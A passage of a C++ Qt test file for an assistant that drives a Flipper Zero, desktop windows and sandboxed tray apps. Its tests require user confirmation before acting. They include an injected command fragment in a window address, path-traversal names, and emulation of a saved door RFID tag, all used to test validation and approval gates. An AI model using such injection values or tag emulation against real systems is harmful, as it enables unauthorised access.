        QCOMPARE(result.value("data").toObject().value("note_id").toInt(), 3);
        backend.runTool("forget", {{"note_id", 2}}, [&result](const QJsonObject &r) { result = r; });
        QVERIFY(result.value("ok").toBool());
        QCOMPARE(backend.notes().all().size(), 1);
        backend.show({{"mood", "happy"}, {"line", "Noted!"}});
        QCOMPARE(backend.cards().last().toMap().value("rows").toList().size(), 2);
    }

    void heJotsOnTheUsersNotepad()
    {
        QTemporaryDir dir;
        Backend backend(dir.path(), false);
        const auto pad = [&backend] {
            QFile file(backend.notepadPath());
            return file.open(QIODevice::ReadOnly) ? QString::fromUtf8(file.readAll()) : QString();
        };
        QJsonObject result;
        const auto jot = [&](const QString &note) {
            backend.runTool("jot", {{"note", note}}, [&result](const QJsonObject &r) { result = r; });
            return result.value("ok").toBool();
        };
        // Onto whatever the user has typed in the tray since, never over it.
        write(backend.notepadPath(), "Buy a CR2032");
        QVERIFY(jot("  The garage fob is  433.92 MHz. "));
        QCOMPARE(pad(), QString("Buy a CR2032\n- The garage fob is 433.92 MHz.\n"));
        write(backend.notepadPath(), "Call Sam\n");
        QVERIFY(jot("Second"));
        QCOMPARE(pad(), QString("Call Sam\n- Second\n"));
        QVERIFY(!jot(QString(501, 'a')));
        QVERIFY(!jot(" "));
        backend.show({{"mood", "happy"}, {"line", "Written down!"}});
        QCOMPARE(backend.cards().last().toMap().value("rows").toList().size(), 2);
        write(backend.notepadPath(), QByteArray(Notes::MaxPad, 'x'));
        QVERIFY(!jot("One more"));
        QVERIFY(result.value("error").toObject().value("message").toString().contains("full"));
    }

    void heWritesAppsForTheSandboxTab()
    {
        if (!TrayApps::available())
            QSKIP("The snappy.sandbox plugin isn't installed here.");
        QTemporaryDir dir;
        Backend backend(dir.path(), false);
        const QString folder = backend.trayAppsDirectory();
        const QString good = "TITLE = \"Name picker\"\nLIVE = False\n"
                             "FIELDS = [{\"key\": \"names\", \"label\": \"Names\", \"type\": \"text\"}]\n\n"
                             "import random\n\ndef run(names):\n    return random.choice(names.split(\",\"))";
        QJsonObject result;
        bool answered = false;
        const auto write = [&](const QString &name, const QString &code) {
            answered = false;
            backend.runTool("tray_app_write", {{"name", name}, {"code", code}}, [&](const QJsonObject &r) {
                result = r;
                answered = true;
            });
        };
        const auto message = [&result] { return result.value("error").toObject().value("message").toString(); };

        // Nothing is written until the user says yes, and nothing on a no.
        // (He is asked once the app has been tried in the sandbox.)
        write("name-picker", good);
        QTRY_VERIFY_WITH_TIMEOUT(!backend.confirmText().isEmpty(), 20000);
        QVERIFY(!answered);
        QVERIFY(backend.confirmText().contains("Name picker"));
        QVERIFY(!QFileInfo::exists(folder + "/name-picker.py"));
        backend.answerConfirm("no");
        QVERIFY(answered && !result.value("ok").toBool());
        QVERIFY(!QFileInfo::exists(folder + "/name-picker.py"));

        write("name-picker", good);
        QTRY_VERIFY_WITH_TIMEOUT(!backend.confirmText().isEmpty(), 20000);
        backend.answerConfirm("yes");
        QVERIFY(answered && result.value("ok").toBool());
        QCOMPARE(result.value("data").toObject().value("replaced").toBool(), false);
        QFile file(folder + "/name-picker.py");
        QVERIFY(file.open(QIODevice::ReadOnly));
        QCOMPARE(QString::fromUtf8(file.readAll()), good + "\n");

        // What wouldn't work as an app is sent back to be fixed, unasked.
        write("broken", "TITLE = \"x\"\ndef run(:\n");
        QVERIFY(answered && message().contains("SyntaxError"));
        write("mismatch", QString(good).replace("run(names)", "run(text)"));
        QVERIFY(answered && message().contains("no parameter"));
        write("window", "import tkinter\n" + good);
        QVERIFY(answered && message().contains("window"));
        write("../escape", good);
        QVERIFY(answered && message().contains("name"));
        write("Bad Name", good);
        QVERIFY(answered && !result.value("ok").toBool());
        write("huge", good + QString(TrayApps::MaxCode, '#'));
        QVERIFY(answered && message().contains("at most"));
        QCOMPARE(QDir(folder).entryList({"*.py"}).size(), 1);
        QVERIFY(!QFileInfo::exists(dir.path() + "/escape.py"));

        // He can list them and read one back, to change it.
        backend.runTool("tray_apps", {}, [&result](const QJsonObject &r) { result = r; });
        const QJsonArray apps = result.value("data").toObject().value("apps").toArray();
        QCOMPARE(apps.size(), 1);
        QCOMPARE(apps.at(0).toObject().value("title").toString(), QString("Name picker"));
        backend.runTool("tray_apps", {{"name", "name-picker"}}, [&result](const QJsonObject &r) { result = r; });
        QCOMPARE(result.value("data").toObject().value("code").toString(), good + "\n");
        backend.runTool("tray_apps", {{"name", "../notepad"}}, [&result](const QJsonObject &r) { result = r; });
        QVERIFY(!result.value("ok").toBool());

        write("name-picker", QString(good).replace("Name picker", "Picker two"));
        QTRY_VERIFY_WITH_TIMEOUT(!backend.confirmText().isEmpty(), 20000);
        QVERIFY(backend.confirmText().contains("name-picker.py"));
        backend.answerConfirm("yes");
        QCOMPARE(result.value("data").toObject().value("replaced").toBool(), true);
        QCOMPARE(TrayApps::list(folder).at(0).toObject().value("title").toString(), QString("Picker two"));

        // An app that draws is tried in the sandbox before the user is asked:
        // a call the drawing library doesn't have comes back to be fixed.
        if (QStandardPaths::findExecutable("bwrap").isEmpty())
            QSKIP("The trial run needs bubblewrap.");
        const QString draws = "TITLE = \"Dot\"\nFIELDS = [{\"key\": \"n\", \"type\": \"number\", \"default\": \"3\"}]\n"
                              "from sandbox import Canvas\n\ndef run(n):\n    c = Canvas(100, 100)\n"
                              "    c.circle(50, 50, 10 * n, fill=\"accent\")\n    c.text(50, 50, n, color=\"bg\")\n"
                              "    return c, {\"n\": n}\n";
        write("dot", QString(draws).replace("color=\"bg\"", "fill=\"bg\""));
        QTRY_VERIFY_WITH_TIMEOUT(answered, 20000);
        QVERIFY(backend.confirmText().isEmpty());
        QVERIFY2(message().contains("TypeError") && message().contains("default field values"), qPrintable(message()));
        QVERIFY(!QFileInfo::exists(folder + "/dot.py"));
        write("dot", draws);
        QTRY_VERIFY_WITH_TIMEOUT(!backend.confirmText().isEmpty(), 20000);
        backend.answerConfirm("yes");
        QVERIFY(answered && result.value("ok").toBool());
        QCOMPARE(result.value("data").toObject().value("trial").toString(), QString("with its defaults it showed a picture and rows"));
        // The app in the guide he learns from is itself a working one.
        const QString guide = TrayApps::guide();
        const int from = guide.indexOf("TITLE = "), to = guide.indexOf("\nFields and run():");
        QVERIFY(from > 0 && to > from);
        write("name-wheel", guide.mid(from, to - from));
        QTRY_VERIFY_WITH_TIMEOUT(answered || !backend.confirmText().isEmpty(), 20000);
        QVERIFY2(!answered, qPrintable(message()));
        backend.answerConfirm("yes");
        QCOMPARE(result.value("data").toObject().value("trial").toString(), QString("with its defaults it showed an animated picture and an answer"));
        // One that plays frames forever is tried for a few frames, not until it ends.
        const QString plays = "TITLE = \"Tick\"\nFPS = 20\nFIELDS = [{\"key\": \"n\", \"type\": \"number\", \"default\": \"2\"}]\n"
                              "from sandbox import Canvas\n\ndef run(n):\n    t = 0\n    while True:\n"
                              "        c = Canvas(100, 100)\n        c.circle(50, 50, 5 + t % 40, fill=\"accent\")\n"
                              "        yield c\n        t += n\n";
        write("tick", plays);
        QTRY_VERIFY_WITH_TIMEOUT(answered || !backend.confirmText().isEmpty(), 20000);
        QVERIFY2(!answered, qPrintable(message()));
        backend.answerConfirm("yes");
        QCOMPARE(result.value("data").toObject().value("trial").toString(), QString("with its defaults it showed frames of a picture"));
        // A frame that fails comes back to be fixed, as a still one does.
        write("tick", QString(plays).replace("t % 40", "t % 40 + missing"));
        QTRY_VERIFY_WITH_TIMEOUT(answered, 20000);
        QVERIFY2(message().contains("NameError"), qPrintable(message()));
        // A tween the library refuses does too.
        write("tick", QString(draws).replace("fill=\"accent\")", "fill=\"accent\").animate(\"spin\", 1)"));
        QTRY_VERIFY_WITH_TIMEOUT(answered, 20000);
        QVERIFY2(message().contains("can't animate"), qPrintable(message()));
        // One that can only fail there (no network, no home) can be let through.
        const QString needsHome = "TITLE = \"Home\"\nimport os\n\ndef run():\n"
                                  "    return len(os.listdir(\"" + dir.path() + "\"))\n";
        write("home", needsHome);
        QTRY_VERIFY_WITH_TIMEOUT(answered, 20000);
        QVERIFY2(message().contains("untested"), qPrintable(message()));
        answered = false;
        backend.runTool("tray_app_write", {{"name", "home"}, {"code", needsHome}, {"untested", true}},
                        [&](const QJsonObject &r) { result = r; answered = true; });
        QVERIFY(backend.confirmText().contains("Home"));
        backend.answerConfirm("yes");
        QVERIFY(result.value("ok").toBool());
        QCOMPARE(result.value("data").toObject().value("trial").toString(), QString("not tried"));
        // The trial leaves nothing behind in his scratch folder.
        result = {};
        backend.runTool("run_command", {{"command", "ls -A | grep -c tray"}}, [&result](const QJsonObject &r) { result = r; });
        QTRY_VERIFY_WITH_TIMEOUT(!result.isEmpty(), 20000);
        QVERIFY2(QJsonDocument(result).toJson().contains("\"0\\n"), QJsonDocument(result).toJson().constData());

        // The tray is told which app to open, with a stamp so it looks again.
        TrayApps::reveal(dir.path() + "/state/last", "name-picker");
        QFile state(dir.path() + "/state/last");
        QVERIFY(state.open(QIODevice::ReadOnly));
        const QStringList lines = QString::fromUtf8(state.readAll()).split('\n');
        QCOMPARE(lines.value(0), QString("name-picker"));
        QCOMPARE(lines.value(1), QString("open"));
        QVERIFY(lines.value(2).toLongLong() > 0);
    }

    void spotifyPlaysOnlyWellFormedIds()
    {
        QString error;
        QCOMPARE(Spotify::playArguments({{"kind", "track"}, {"id", "2JiDi0qAXsPwhPqA2qaKGt"},
                                         {"then_ids", QJsonArray{"abc123"}}}, &error),
                 QStringList({"play-tracks", "2JiDi0qAXsPwhPqA2qaKGt", "abc123"}));
        QCOMPARE(Spotify::playArguments({{"kind", "album"}, {"id", "1TkbyIkf6GSrO5e7gWS4AM"},
                                         {"start_track_id", "2JiDi0qAXsPwhPqA2qaKGt"}}, &error),
                 QStringList({"play-context", "album", "1TkbyIkf6GSrO5e7gWS4AM", "2JiDi0qAXsPwhPqA2qaKGt"}));
        QCOMPARE(Spotify::playArguments({{"kind", "liked"}, {"shuffle", true}}, &error),
                 QStringList({"play-liked", "shuffle"}));
        // Nothing that isn't an id gets near the script.
        QVERIFY(Spotify::playArguments({{"kind", "track"}, {"id", "spotify:track:x"}}, &error).isEmpty());
        QVERIFY(Spotify::playArguments({{"kind", "track"}, {"id", "abc"}, {"then_ids", QJsonArray{"-x"}}}, &error).isEmpty());
        QVERIFY(Spotify::playArguments({{"kind", "show"}, {"id", "abc"}}, &error).isEmpty());
        QVERIFY(Spotify::playArguments({{"kind", "artist"}, {"id", "abc"}, {"start_track_id", "def"}}, &error).isEmpty());
        QJsonArray many;
        for (int i = 0; i < Spotify::MaxTracks; ++i)
            many << QString("t%1").arg(i);
        QVERIFY(Spotify::playArguments({{"kind", "track"}, {"id", "abc"}, {"then_ids", many}}, &error).isEmpty());

        const QByteArray search = R"({"tracks":[{"id":"2JiDi0qAXsPwhPqA2qaKGt","name":"Bohemian  Rhapsody",
            "artists":[{"id":"q","name":"Queen"}],"album":{"id":"1TkbyIkf6GSrO5e7gWS4AM","name":"A Night At The Opera"},
            "duration":{"secs":354,"nanos":0}},{"id":"bad id","name":"Skipped"}],
            "artists":[{"id":"1dfeR4HaWDbWqFHLkxsg1d","name":"Queen"}],
            "playlists":[{"id":"p1","name":"Rock","owner":["Someone","x"]}]})";
        const QJsonObject found = Spotify::searchResults(search);
        QCOMPARE(found.value("tracks").toArray().size(), 1);
        const QJsonObject track = found.value("tracks").toArray().first().toObject();
        QCOMPARE(track.value("name").toString(), QString("Bohemian Rhapsody"));
        QCOMPARE(track.value("artists").toString(), QString("Queen"));
        QCOMPARE(track.value("album_id").toString(), QString("1TkbyIkf6GSrO5e7gWS4AM"));
        QCOMPARE(track.value("seconds").toInt(), 354);
        QCOMPARE(found.value("playlists").toArray().first().toObject().value("owner").toString(), QString("Someone"));
        QVERIFY(found.value("albums").toArray().isEmpty());

        QCOMPARE(Spotify::failureFor("no-active-device\n").value("error").toObject().value("code").toString(),
                 QString("no-active-device"));
        // Tests offer no Spotify tools.
        QVERIFY(Spotify(false).tools().isEmpty());
    }

    void capturesCanBeNamedAndRecognised()
    {
        QTemporaryDir dir;
        Backend backend(dir.path(), false);
        const QJsonObject fob = Analysis::lfrfid("EM4100", QByteArray::fromHex("1A00C0FFEE"));
        const int first = backend.captures().add(fob);
        QJsonObject result;
        backend.runTool("capture_label", {{"capture_id", first}, {"label", "gym fob"}}, [&result](const QJsonObject &r) { result = r; });
        QCOMPARE(result.value("data").toObject().value("label").toString(), QString("gym fob"));
        QCOMPARE(backend.captures().search("gym").size(), 1);
        backend.runTool("capture_label", {{"capture_id", 99}, {"label", "x"}}, [&result](const QJsonObject &r) { result = r; });
        QVERIFY(!result.value("ok").toBool());

        // The same bytes read again point back at the named capture; other
        // tags and other kinds don't.
        const int second = backend.captures().add(fob);
        const QJsonArray same = backend.captures().sameAs("rfid", "1A00C0FFEE", second);
        QCOMPARE(same.size(), 1);
        QCOMPARE(same[0].toObject().value("label").toString(), QString("gym fob"));
        QVERIFY(backend.captures().sameAs("rfid", "1A00C0FFEF", second).isEmpty());
        QVERIFY(backend.captures().sameAs("nfc", "1A00C0FFEE", second).isEmpty());
        QVERIFY(backend.captures().sameAs("rfid", "%", second).isEmpty());
    }

    void actingToolsWaitForAYes()
    {
        QTemporaryDir dir;
        Backend backend(dir.path(), false);
        auto *port = new FakePort;
        const QByteArray key = "Filetype: Flipper RFID key\nVersion: 1\nKey type: EM4100\nData: 1A 00 C0 FF EE\n";
        port->replies["help"] = "help info rfid storage";
        port->replies["storage read /ext/lfrfid/Door.rfid"] = "Size: " + QString::number(key.size()) + "\r\n" + QString::fromUtf8(key);
        port->replies["rfid emulate EM4100 1A00C0FFEE"] = "Emulating EM4100...\r\nPress Ctrl+C to abort";
        port->streaming << "rfid emulate EM4100 1A00C0FFEE";
        backend.flipper().attach(port);
        QTRY_VERIFY(backend.flipper().connected());
        QTRY_VERIFY(!backend.flipper().busy());
        backend.flipper().setMirror(false);
        const int before = port->written.size();
        const QJsonObject input{{"path", "/ext/lfrfid/Door.rfid"}, {"seconds", 2}};

        // Asked, and refused: nothing reaches the Flipper.
        QJsonObject result;
        backend.runTool("emulate_saved", input, [&result](const QJsonObject &r) { result = r; });
        QVERIFY(result.isEmpty());
        QVERIFY(!backend.confirmText().isEmpty());
        QCOMPARE(backend.confirmDetail(), QString("/ext/lfrfid/Door.rfid"));
        QCOMPARE(backend.state().value("confirm").toObject().value("text").toString(), backend.confirmText());
        backend.say("No."); // said aloud counts
        QCOMPARE(result.value("error").toObject().value("code").toString(), QString("denied"));
        QVERIFY(backend.confirmText().isEmpty());
        QCOMPARE(port->written.size(), before);

        // Asked again, and allowed: emulated for the time given, then stopped.
        result = {};
        backend.runTool("emulate_saved", input, [&result](const QJsonObject &r) { result = r; });
        QVERIFY(backend.command({{"cmd", "confirm"}, {"text", "yes"}}).value("ok").toBool());
        QTRY_VERIFY_WITH_TIMEOUT(!result.isEmpty(), 8000);
        QVERIFY(result.value("ok").toBool());
        QCOMPARE(port->written.mid(before), QStringList({"storage read /ext/lfrfid/Door.rfid", "rfid emulate EM4100 1A00C0FFEE", "^C"}));
        QVERIFY(!backend.command({{"cmd", "confirm"}, {"text", "yes"}}).value("ok").toBool()); // nothing waiting

        // "Always" stops the asking for that kind of action only.
        result = {};
        backend.runTool("emulate_saved", {{"path", "/ext/u2f/key.rfid"}}, [&result](const QJsonObject &r) { result = r; });
        backend.answerConfirm("always");
        QCOMPARE(result.value("error").toObject().value("code").toString(), QString("bad_args")); // not a saved tag
        QCOMPARE(backend.trusted(), QStringList({"emulate"}));
        result = {};
        backend.runTool("emulate_saved", {{"path", "/ext/nfc/x.txt"}}, [&result](const QJsonObject &r) { result = r; });
        QVERIFY(!result.isEmpty()); // went straight through, and was refused on its merits
        QVERIFY(backend.confirmText().isEmpty());
    }

    void aPlanIsApprovedOnceAndStepsRunInOrder()
    {
        QTemporaryDir dir;
        Backend backend(dir.path(), false);
        auto *port = new FakePort;
        const QByteArray key = "Filetype: Flipper RFID key\nVersion: 1\nKey type: EM4100\nData: 1A 00 C0 FF EE\n";
        port->replies["help"] = "help info rfid storage";
        port->replies["storage read /ext/lfrfid/Door.rfid"] = "Size: " + QString::number(key.size()) + "\r\n" + QString::fromUtf8(key);
        port->replies["rfid emulate EM4100 1A00C0FFEE"] = "Emulating EM4100...\r\nPress Ctrl+C to abort";
        port->streaming << "rfid emulate EM4100 1A00C0FFEE";
        backend.flipper().attach(port);
        QTRY_VERIFY(backend.flipper().connected());
        QTRY_VERIFY(!backend.flipper().busy());
        backend.flipper().setMirror(false);

        // Offered alongside an acting tool.
        QStringList names;
        for (const auto &tool : backend.tools())
            names << tool.toObject().value("name").toString();
        QVERIFY(names.contains("emulate_saved") && names.contains("plan_steps"));

        // Two calls in one round: the second waits its turn instead of
        // failing because the first is still waiting for an answer.
        const QJsonObject bad{{"path", "/ext/nfc/x.txt"}};
        QJsonObject first, second;
        backend.queueTool("emulate_saved", bad, [&first](const QJsonObject &r) { first = r; });
        backend.queueTool("emulate_saved", bad, [&second](const QJsonObject &r) { second = r; });
        QVERIFY(!backend.confirmText().isEmpty());
        QVERIFY(first.isEmpty() && second.isEmpty());
        backend.answerConfirm("no");
        QCOMPARE(first.value("error").toObject().value("code").toString(), QString("denied"));
        QVERIFY(second.isEmpty());
        QVERIFY(!backend.confirmText().isEmpty()); // now the second asks
        backend.answerConfirm("no");
        QCOMPARE(second.value("error").toObject().value("code").toString(), QString("denied"));

        // A plan of one step is no plan.
        QJsonObject result;
        backend.runTool("plan_steps", {{"steps", QJsonArray{"emulate the door tag"}}}, [&result](const QJsonObject &r) { result = r; });
        QCOMPARE(result.value("error").toObject().value("code").toString(), QString("bad_args"));

        // One yes for the list, and then the steps go straight through.
        result = {};
        backend.runTool("plan_steps", {{"steps", QJsonArray{"Read the door tag", "  emulate   it "}}},
                        [&result](const QJsonObject &r) { result = r; });
        QCOMPARE(backend.confirmText(), QString("Do these 2 steps?"));
        QCOMPARE(backend.confirmDetail(), QString("1. Read the door tag\n2. emulate it"));
        backend.answerConfirm("yes");
        QVERIFY(result.value("ok").toBool() && backend.planApproved());
        const int before = port->written.size();
        result = {};
        backend.runTool("emulate_saved", {{"path", "/ext/lfrfid/Door.rfid"}, {"seconds", 1}},
                        [&result](const QJsonObject &r) { result = r; });
        QVERIFY(backend.confirmText().isEmpty());
        QTRY_VERIFY_WITH_TIMEOUT(!result.isEmpty(), 8000);
        QVERIFY(result.value("ok").toBool());
        QVERIFY(port->written.mid(before).contains("rfid emulate EM4100 1A00C0FFEE"));

        // It lasts one turn; "always" for plans skips the question from then on.
        backend.cancel();
        QVERIFY(!backend.planApproved());
        result = {};
        backend.runTool("emulate_saved", bad, [&result](const QJsonObject &r) { result = r; });
        QVERIFY(!backend.confirmText().isEmpty());
        backend.answerConfirm("no");
        result = {};
        backend.runTool("plan_steps", {{"steps", QJsonArray{"a", "b"}}}, [&result](const QJsonObject &r) { result = r; });
        backend.answerConfirm("always");
        QCOMPARE(backend.trusted(), QStringList({"plan"}));
        backend.cancel();
        result = {};
        backend.runTool("plan_steps", {{"steps", QJsonArray{"c", "d"}}}, [&result](const QJsonObject &r) { result = r; });
        QVERIFY(result.value("ok").toBool() && backend.confirmText().isEmpty() && backend.planApproved());

        // A turn dropped mid-queue takes its waiting steps with it.
        backend.cancel();
        result = {};
        QJsonObject left;
        backend.queueTool("emulate_saved", bad, [&result](const QJsonObject &r) { result = r; });
        backend.queueTool("plan_steps", {{"steps", QJsonArray{"e", "f"}}}, [&left](const QJsonObject &r) { left = r; });
        backend.cancel();
        QTest::qWait(50);
        QVERIFY(left.isEmpty());
    }

    void terminalsOpenInFoldersTheUserHas()
    {
        QTemporaryDir home;
        QDir(home.path()).mkpath("Work/wexxy/src");
        QDir(home.path()).mkpath("Work/old/wexxy");
        QDir(home.path()).mkpath(".cache/wexxy");
        QDir(home.path()).mkpath("notes");
        const QString root = QDir(home.path()).canonicalPath();
        QCOMPARE(Desktop::resolveFolder("~/Work/wexxy", home.path()), root + "/Work/wexxy");
        QCOMPARE(Desktop::resolveFolder("Work/wexxy/", home.path()), root + "/Work/wexxy");
        QCOMPARE(Desktop::resolveFolder(root + "/notes", home.path()), root + "/notes");
        QCOMPARE(Desktop::resolveFolder("", home.path()), root);
        // Outside home, or not there: nothing, and the folders of that name.
        QStringList closest;
        QVERIFY(Desktop::resolveFolder("/etc", home.path(), &closest).isEmpty());
        QVERIFY(Desktop::resolveFolder("~/../", home.path()).isEmpty());
        QVERIFY(Desktop::resolveFolder("Wexxy", home.path(), &closest).isEmpty());
        QCOMPARE(closest, QStringList({"~/Work/wexxy", "~/Work/old/wexxy"})); // shallowest first, no hidden ones
        QVERIFY(Desktop::resolveFolder("Work/wexxy/src/main.cpp", home.path()).isEmpty());

        QCOMPARE(Desktop::terminalArguments("/h/app", {}), QStringList({"--", "xdg-terminal-exec", "--dir=/h/app"}));
        const QStringList withCommand = Desktop::terminalArguments("/h/app", "claude 'add a toggle'");
        QCOMPARE(withCommand.mid(3, 2), QStringList({"bash", "-ic"}));
        QVERIFY(withCommand.last().startsWith("claude 'add a toggle'\nexec "));

        QCOMPARE(Desktop::confirmKind("open_terminal"), QString("terminal"));
        QVERIFY(Desktop::confirmKind("wait").isEmpty());
        const QJsonObject asked = Desktop::describe("open_terminal", {{"folder", "~/Work/app"}, {"command", "claude 'hi'"}});
        QCOMPARE(asked.value("summary").toString(), QString("Open a terminal in ~/Work/app and run this?"));
        QCOMPARE(asked.value("detail").toString(), QString("claude 'hi'"));
    }

    void desktopActionsAreFencedIn()
    {
        QCOMPARE(Desktop::confirmKind("type_text"), QString("typing"));
        QCOMPARE(Desktop::confirmKind("copy_text"), QString("clipboard"));
        QCOMPARE(Desktop::confirmKind("manage_window"), QString("windows"));
        QCOMPARE(Desktop::confirmKind("open_on_desktop"), QString("opening"));
        QVERIFY(Desktop::confirmKind("look_at_desktop").isEmpty());
        QVERIFY(Desktop::confirmKind("set_reminder").isEmpty());
        QCOMPARE(Desktop::describe("copy_text", {{"text", "hello"}}).value("detail").toString(), QString("hello"));

        // Window actions only name windows that exist, and nothing typed by
        // the model ends up inside the dispatcher unchecked.
        const QJsonArray clients = desktopClients() << QJsonObject{{"address", "0x55aa01"}, {"class", "foot"}};
        QString error;
        QCOMPARE(Desktop::dispatcher("focus", "0x55aa01", 0, clients, &error),
                 QString("hl.dsp.focus({ window = \"address:0x55aa01\" })"));
        QCOMPARE(Desktop::dispatcher("move_to_workspace", "0x55aa01", 3, clients, &error),
                 QString("hl.dsp.window.move({ workspace = \"3\", follow = false, window = \"address:0x55aa01\" })"));
        QCOMPARE(Desktop::dispatcher("workspace", "", 4, clients, &error), QString("hl.dsp.focus({ workspace = \"4\" })"));
        QVERIFY(Desktop::dispatcher("close", "0x55aa02", 0, clients, &error).isEmpty());
        QVERIFY(Desktop::dispatcher("close", "0x55aa01\" }) os.exit(", 0, clients, &error).isEmpty());
        QVERIFY(Desktop::dispatcher("move_to_workspace", "0x55aa01", 11, clients, &error).isEmpty());
        QVERIFY(Desktop::dispatcher("explode", "0x55aa01", 0, clients, &error).isEmpty());

        // Apps are found by the name their desktop entry gives.
        QTemporaryDir dir;
        write(dir.path() + "/firefox.desktop", "[Desktop Entry]\nType=Application\nName=Firefox\n[Desktop Action new]\nName=New Window\n");
        write(dir.path() + "/files.desktop", "[Desktop Entry]\nType=Application\nName=Files\n");
        write(dir.path() + "/file-roller.desktop", "[Desktop Entry]\nType=Application\nName=File Roller\n");
        write(dir.path() + "/hidden.desktop", "[Desktop Entry]\nType=Application\nName=Hidden Thing\nNoDisplay=true\n");
        const QJsonArray apps = Desktop::appsIn({dir.path()});
        QCOMPARE(apps.size(), 3);
        QCOMPARE(Desktop::appFor(apps, "firefox"), QString("firefox.desktop"));
        QCOMPARE(Desktop::appFor(apps, "Files"), QString("files.desktop")); // exact beats partial
        QVERIFY(Desktop::appFor(apps, "file").isEmpty());                    // two fit: ask, don't guess
        QVERIFY(Desktop::appFor(apps, "Hidden Thing").isEmpty());
    }

    void withoutAFlipperOnlyTheLibraryIsOnOffer()
    {
        QTemporaryDir dir;
        Backend backend(dir.path(), false);
        QStringList names;
        for (const auto &tool : backend.tools())
            names << tool.toObject().value("name").toString();
        names.removeAll("run_command"); // offered only where bubblewrap is installed
        names.removeAll("tray_app_write"); // offered only where the Sandbox tab's plugin is installed
        names.removeAll("tray_apps");
        QCOMPARE(names, QStringList({"capture_search", "capture_get", "capture_label", "capture_compare", "write_report",
                                    "recent_events", "remember", "forget", "jot"}));
        QVERIFY(backend.statusLine().contains("not connected"));
        QCOMPARE(backend.command({{"cmd", "mood"}, {"text", "excited"}}).value("ok").toBool(), true);
        QCOMPARE(backend.mood(), QString("excited"));
        QVERIFY(!backend.command({{"cmd", "mood"}, {"text", "grumpy"}}).value("ok").toBool());
    }

    void handsFreeClipEndsWhenTheSpeakerStops()
    {
        const auto levels = [](std::initializer_list<QPair<int, double>> runs) {
            QList<double> list;
            for (const auto &run : runs)
                for (int i = 0; i < run.first; ++i)
                    list << run.second;
            return list;
        };
        // Room noise at 80, speech at 2000, in tenths of a second.
        QCOMPARE(Voice::endpoint(levels({{3, 80}})), 0);                         // too soon to tell
        QCOMPARE(Voice::endpoint(levels({{10, 80}, {15, 2000}})), 0);            // still talking
        QCOMPARE(Voice::endpoint(levels({{10, 80}, {15, 2000}, {17, 80}})), 0);  // a pause, not the end
        QCOMPARE(Voice::endpoint(levels({{10, 80}, {15, 2000}, {18, 80}})), 1);  // done: send it
        QCOMPARE(Voice::endpoint(levels({{49, 80}})), 0);
        QCOMPARE(Voice::endpoint(levels({{50, 80}})), -1);                       // nobody spoke
        QCOMPARE(Voice::endpoint(levels({{5, 80}, {294, 2000}})), 0);            // a long sentence
        QCOMPARE(Voice::endpoint(levels({{5, 80}, {295, 2000}})), 1);            // long enough
        // A loud room is still just the room, and one bump isn't speech.
        QCOMPARE(Voice::endpoint(levels({{3, 3}, {20, 1100}, {1, 2600}, {30, 1200}})), -1);
        QCOMPARE(Voice::endpoint(levels({{3, 3}, {10, 1100}, {12, 6000}, {18, 1200}})), 1);
    }

    void theSendCountdownOnlyRunsOnceTheyHaveGoneQuiet()
    {
        const auto levels = [](std::initializer_list<QPair<int, double>> runs) {
            QList<double> list;
            for (const auto &run : runs)
                for (int i = 0; i < run.first; ++i)
                    list << run.second;
            return list;
        };
        QCOMPARE(Voice::sendingIn(levels({{20, 80}})), -1.0);                        // nobody has spoken
        QCOMPARE(Voice::sendingIn(levels({{10, 80}, {15, 2000}})), -1.0);            // talking
        QCOMPARE(Voice::sendingIn(levels({{10, 80}, {15, 2000}, {3, 80}})), -1.0);   // between words
        QCOMPARE(Voice::sendingIn(levels({{10, 80}, {15, 2000}, {9, 80}})), 0.5);    // half the wait left
        QCOMPARE(Voice::sendingIn(levels({{10, 80}, {15, 2000}, {18, 80}})), 0.0);
        // A follow-up gives up sooner than a first question does.
        QCOMPARE(Voice::endpoint(levels({{40, 80}})), 0);
        QCOMPARE(Voice::endpoint(levels({{40, 80}}), 40), -1);

        QCOMPARE(Voice::meterValue(50), 0.0);
        QCOMPARE(Voice::meterValue(30000), 1.0);
        QVERIFY(Voice::meterValue(1000) > 0.4 && Voice::meterValue(1000) < 0.7);
    }

    void hisOwnChirpsAreNotSomeoneSpeakingOverHim()
    {
        // Three seconds of chirping at full volume, as loud as a microphone
        // could hear it: there is nothing in it under 350 Hz.
        QByteArray chirps;
        for (const QString mood : {"worried", "thinking", "happy"})
            chirps += Chirp::render("Ooh, an EM4100! Super old-school 125 kHz tag.", mood, 1.0).pcm;
        chirps = chirps.left(Chirp::SampleRate * 2 * 3);
        const QList<double> quiet = Voice::lowBandLevels(chirps, Chirp::SampleRate);
        QCOMPARE(quiet.size(), 30);
        QVERIFY(!Voice::spokenOver(quiet));

        // A voice over the same chirps: a 140 Hz hum with its harmonics, at
        // a modest level, from the second second on.
        QByteArray both = chirps;
        for (int i = Chirp::SampleRate; i < Chirp::SampleRate * 3; ++i) {
            const double t = double(i) / Chirp::SampleRate;
            const double voice = 1200 * std::sin(2 * M_PI * 140 * t) + 800 * std::sin(2 * M_PI * 280 * t)
                                 + 500 * std::sin(2 * M_PI * 420 * t);
            const qint16 was = qFromLittleEndian<qint16>(both.constData() + i * 2);
            qToLittleEndian<qint16>(qint16(qBound(-32000.0, was + voice, 32000.0)), both.data() + i * 2);
        }
        const QList<double> spoken = Voice::lowBandLevels(both, Chirp::SampleRate);
        QVERIFY(!Voice::spokenOver(spoken.first(10)));
        QVERIFY(Voice::spokenOver(spoken.first(14)));
        // A bump on the desk is one tenth of a second, not three.
        QVERIFY(!Voice::spokenOver({5, 5, 5, 40, 40, 40, 40, 40, 4000, 40}));
    }

    void theScreenShowsWhatTheMicrophoneHears()
    {
        QImage screen(Lcd::Width, Lcd::Height, QImage::Format_ARGB32_Premultiplied);
        screen.fill(Qt::transparent);
        Lcd::drawMeter(screen, {0.0, 1.0}, 0.5);
        const auto inked = [&screen](int x, int y) { return qAlpha(screen.pixel(x, y)) == 255; };
        // The newest level is the bar at the right edge, at full height; the
        // silent one before it is a single row.
        QVERIFY(inked(124, 0) && inked(126, 8) && !inked(127, 4));
        QVERIFY(inked(120, 4) && !inked(120, 3) && !inked(120, 5));
        QVERIFY(!inked(116, 4));
        // Half the wait is half the line, and nothing strays below it.
        QVERIFY(inked(63, 11) && inked(63, 12) && !inked(64, 11));
        for (int x = 0; x < Lcd::Width; ++x)
            QVERIFY(!inked(x, 9) && !inked(x, 13));
    }

    void signalCardsAreDrawnFromTheCapture()
    {
        // NEC: 9 ms and 4.5 ms of header, then address, its inverse,
        // command, its inverse, low bit first, and a closing mark.
